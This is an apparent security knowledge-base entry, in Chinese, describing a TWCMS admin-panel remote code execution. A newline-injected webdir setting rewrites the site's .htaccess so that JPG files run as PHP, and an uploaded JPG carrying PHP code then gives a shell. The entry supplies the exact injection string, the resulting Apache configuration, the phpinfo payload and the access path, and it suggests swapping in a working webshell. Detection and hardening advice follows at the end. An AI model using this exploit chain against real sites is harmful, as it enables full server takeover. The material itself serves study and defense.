---
id: web-php-rce-twcms-webdir-htaccess-sethandler-jpg-webshell
title: TWCMS 后台伪静态设置把 webdir 原样拼进生成的 .htaccess：注入 </IfModule> 与 SetHandler 后上传 jpg 缩略图按 PHP 解析 getshell
type: scenario
domain: web
path: web/php/rce
technique: cms-pseudostatic-webdir-inject-htaccess-sethandler-upload-jpg
aliases:
- TWCMS .htaccess 注入
- 伪静态 webdir 注入
- 创建.htaccess SetHandler jpg
- 缩略图上传 jpg 解析 PHP
- 后台配置写 htaccess getshell
tags:
- php
- cms
- htaccess
- apache
- sethandler
- file-write
- file-upload
- jpg
- webshell
- admin
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V844
  verified_at: '2026-11-16T05:05:59+08:00'
  notes: 已对照原文与 13 张图核对：link() 中 RewriteBase 拼接 cfg 的 webdir 字段直出、kv xget/xset、R("webdir","P") 取值、tw_kv cfg、生成 .htaccess 与 jpg 执行 phpinfo（img09/11）均一致。修正：webdir 值须保留 /TWCMS/ 前缀后换行接注入串（原文 POST img07），原草稿省略前缀会导致 RewriteBase 行残留闭合标签成为普通参数、配置结构错误；staging 与 knowledge 已同步修正。原文未给 TWCMS 版本，versions 留空；PoC 未复跑
---

## 一句话结论

TWCMS 后台「设置→链接设置→伪静态设置」在生成 .htaccess 时把数据库里的 `cfg['webdir']` 原样拼进 `RewriteBase` 行，攻击者把 `webdir` 存成「原目录前缀 + 换行 + `</IfModule>…`」的多行内容并点击「创建 .htaccess」，站根 .htaccess 就会多出 `<FilesMatch "jpg">SetHandler application/x-httpd-php</FilesMatch>`；随后通过「我的→发布文章→上传缩略图」上传内容为 PHP 代码的 jpg，图片链接里的 `_thumb` 是程序给缩略图另存的名字，去掉 `_thumb` 访问原图即可让 Apache 把 jpg 交给 PHP 执行，得到完整 RCE。

## 原理

- **配置值直出到 .htaccess**：`setting_control.class.php` 的 `link()` 从 `$this->kv->xget('cfg')` 取整份 cfg（`tw_kv` 表中 k=cfg 的 JSON），随后用字符串拼接构造 Apache 伪静态规则，其中 `RewriteBase '.$cfg['webdir']` 直接把 webdir 值写进规则文本；该文本再由页面「创建 .htaccess」落盘到站点根。`webdir` 在「基本设置」里由 `$this->kv->xset('webdir', R('webdir','P'), 'cfg')` 写入，`R()` 只是按 `var` 参数从 `$_POST` 取值，无任何过滤，因此 webdir 完全可控。
- **为什么注入成立**：生成的规则是一段 Apache 配置文本，webdir 位于行中；提交带换行的值 `</IfModule>` + `<FilesMatch "jpg">` + `SetHandler application/x-httpd-php` + `</FilesMatch>` + `<IfModule mod_rewrite.c>`，会把原本闭合的 `<IfModule mod_rewrite.c>` 提前闭合，并插入独立的 FilesMatch 块，再重新打开 IfModule 让后面的 RewriteCond/RewriteRule 语法仍然有效。最终 .htaccess 结构合法，但 jpg 后缀被 mod_php 接管。
- **为什么危害落在上传目录之外**：这段 .htaccess 在站点根生效（RewriteBase 的目录），对整站任意 jpg 生效；上传点不需要允许 .htaccess，也不需要可执行后缀。
- **缩略图命名规律提供原图地址**：缩略图上传后程序用 `thumb_name($filename)` 生成 `<去扩展名>_thumb.jpg` 的缩略图，原图文件名保持不变。页面给出的图像链接指向 `..._thumb.jpg`，删掉 `_thumb` 即得原图 URL；原图内容是攻击者上传的 PHP 代码，被 SetHandler 交给 PHP 解析。
- **为什么能上传 PHP 内容**：上传点只按图片后缀/图片处理流程接受 jpg，未校验内容；PHP 代码与图片数据可以同文件共存，解析时只有 `<?php ... ?>` 段被执行。

## 触发条件

- 目标为 TWCMS（TWcms）且站点由 Apache 以 mod_php 运行、`AllowOverride` 允许 .htaccess 生效（文章环境 Apache 2.4.23 / PHP 5.5.38）。
- 攻击者拥有后台管理员会话（可进入设置与伪静态设置、点击创建 .htaccess）。
- 存在可发布文章并上传缩略图的账号功能（文章演示用后台「我的→发布文章」），上传点接受 jpg。
- Web 进程对站点根 .htaccess 有写权限。

## 利用步骤

1. 登录后台，进入「设置→链接设置→伪静态设置」的 Apache 页签，确认页面展示当前 .htaccess 规则（含 `RewriteBase <webdir>` 行）。
2. 进入「基本设置」，把 webdir 保存为「原所在目录 + 换行 + 注入串」：先保留 `/TWCMS/` 前缀（原文 POST 中 webdir 值以 `/TWCMS/` 开头），再换行接注入内容，使 `RewriteBase /TWCMS/` 行合法、`</IfModule>` 独立成行闭合外层 IfModule：
   ```
   /TWCMS/
   </IfModule>
   <FilesMatch "jpg">
   SetHandler application/x-httpd-php
   </FilesMatch>
   <IfModule mod_rewrite.c>
   ```
3. 回到伪静态设置点击「创建 .htaccess」，查看站点根 .htaccess，确认出现 FilesMatch/SetHandler 块且其余 Rewrite 规则完整。
4. 在「我的→发布文章→上传缩略图」上传内容为 `<?php phpinfo(); ?>`（或一句话）的 jpg；页面返回带 `_thumb` 的图片链接。
5. 去掉链接文件名中的 `_thumb` 访问原图（如 `.../upload/article/202201/30/<hash>.jpg`），PHP 代码被执行（原文回显 phpinfo）；替换为功能 webshell。
6. 清理时把 webdir 改回原值并重新创建 .htaccess，删除上传的 jpg。

## PoC

webdir 值（保存到基本设置；保留原目录前缀后换行接注入串）：

```text
/TWCMS/
</IfModule>
<FilesMatch "jpg">
SetHandler application/x-httpd-php
</FilesMatch>
<IfModule mod_rewrite.c>
```

生成的 .htaccess（关键部分）：

```apache
<IfModule mod_rewrite.c>
RewriteEngine On
RewriteBase /TWCMS/
</IfModule>
<FilesMatch "jpg">
SetHandler application/x-httpd-php
</FilesMatch>
<IfModule mod_rewrite.c>
RewriteCond %{REQUEST_FILENAME} !-f
RewriteCond %{REQUEST_FILENAME} !-d
RewriteRule (.+) index.php?rewrite=$1 [L]
</IfModule>
```

上传的 jpg 内容与访问：

```text
<?php phpinfo(); ?>
GET /TWCMS/upload/article/202201/30/15132861f63a98cb20085eyPl.jpg
（页面给出的缩略图链接中文件名含 _thumb，去掉后即上址）
```

## 变体与关联

- 变体：webdir 注入 `AddType application/x-httpd-php .jpg` 可替代 FilesMatch/SetHandler；也可用 `php_value` 指令族。
- 变体：若某一目录的 .htaccess 由后台生成，先闭合外层 `<IfModule>` 再插入自定义块是通用构造法；Nginx/IIS 页签对应的规则文件同理检查是否直出配置值。
- 关联：[[web-php-rce-cms-template-mb-newline-inject-htaccess-sethandler-getshell]]（后台模板名换行注入覆盖根 .htaccess，同为「后台写 .htaccess + 上传图片解析」但入口不同）、[[web-generic-file-upload-htaccess-handler-override]]（直接上传 .htaccess 的基础手法）、[[web-generic-file-upload-cookie-admin-htaccess-png-race-webshell]]（.htaccess 覆盖 + 图片解析的竞态变体）。
- 该 CMS 的缩略图命名 `substr($filename,0,strrpos($filename,'.')).'_thumb.jpg'` 也提示：拿到缩略图链接后应检查原图路径是否可直接访问。

## 检测与防御

- 检测：`tw_kv` 表中 cfg 的 webdir 出现换行、`<`、`>`、`SetHandler`、`AddType`、`IfModule` 等配置指令关键字；站点根 .htaccess 内容变化告警；上传目录出现内容含 `<?php` 的 jpg 且被 PHP 进程处理。
- 防御：生成 .htaccess 前对 webdir 做严格白名单（仅允许 `/`、字母数字、`-`、`_`），拒绝换行与配置分隔符；不要由后台动态写站点根配置文件，伪静态规则固化在 Apache 主配置；`AllowOverride None` 或至少限制 FileInfo/Rewrite；上传图片做真实内容检测并重编码；Web 进程对 .htaccess 无写权限。
